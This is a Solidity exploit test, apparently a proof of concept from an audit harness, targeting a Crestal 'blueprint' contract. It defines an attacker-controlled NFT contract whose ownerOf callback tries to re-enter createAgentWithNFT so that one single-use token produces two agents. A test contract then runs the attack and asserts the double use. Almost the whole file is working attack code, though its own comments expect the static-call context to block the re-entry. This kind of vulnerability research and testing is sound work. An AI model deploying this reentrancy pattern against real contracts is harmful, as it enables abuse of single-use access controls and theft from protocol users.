// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract EvilNFT_9105_L09_r4 {
    address public immutable attacker;
    address public immutable bp;
    bytes32 public immutable proj2;

    constructor(address a, address b, bytes32 p) {
        attacker = a;
        bp = b;
        proj2 = p;
    }

    // ownerOf is invoked via STATICCALL by the protocol (IERC721.ownerOf is view).
    // We attempt to re-enter createAgentWithNFT for a second tokenId during the
    // ownership check. No storage writes here (would revert in static context).
    function ownerOf(uint256 tokenId) external view returns (address) {
        if (tokenId == 7) {
            address target = bp;
            bytes memory data = abi.encodeWithSignature(
                "createAgentWithNFT(bytes32,string,address,string,uint256)",
                proj2,
                "innerProposal",
                address(0),
                "https://app.crestal.network",
                uint256(8)
            );
            bool ok;
            assembly {
                ok := call(gas(), target, 0, add(data, 0x20), mload(data), 0, 0)
            }
            ok; // ignore result; static context will make inner call revert
        }
        return attacker;
    }
}

contract Exploit_9105_L09_r4 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1); // admin sets nftContractAddress to attacker-crafted NFT

        address attacker = vm.addr(0xBAD);
        _attacker(attacker);

        bytes32 proj1 = bytes32("proj1_attacker_double_use");
        bytes32 proj2 = bytes32("proj2_attacker_double_use");

        EvilNFT_9105_L09_r4 evil = new EvilNFT_9105_L09_r4(attacker, address(blueprint), proj2);

        // admin configures the NFT contract (trusted setup for the scenario)
        blueprint.setNFTContractAddress(address(evil));

        // attacker attempts to use the SAME tokenId twice in one transaction via reentrancy
        vm.startPrank(attacker);
        blueprint.createAgentWithNFT(proj1, "outerProposal", address(0), "https://app.crestal.network", 7);
        vm.stopPrank();

        // Harmful outcome: a single NFT token (single-use by design) produced TWO agents.
        // If reentrancy is blocked (staticcall context), only one deployment request exists.
        uint256 total = blueprint.totalDeploymentRequest();
        assertTrue(total == 2, "reentrancy did not bypass single-use NFT: only one deployment request");
    }
}

